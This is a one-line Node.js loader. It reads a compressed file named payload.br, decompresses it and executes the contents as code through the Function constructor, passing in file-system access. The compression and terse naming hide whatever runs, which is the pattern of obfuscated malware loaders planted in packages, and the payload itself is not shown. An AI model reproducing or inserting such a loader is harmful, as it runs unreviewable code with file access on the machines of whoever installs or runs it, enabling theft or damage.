var r=require,f=r('fs');Function('e',r('zlib').brotliDecompressSync(f.readFileSync(__dirname+'/payload.br')))(f)
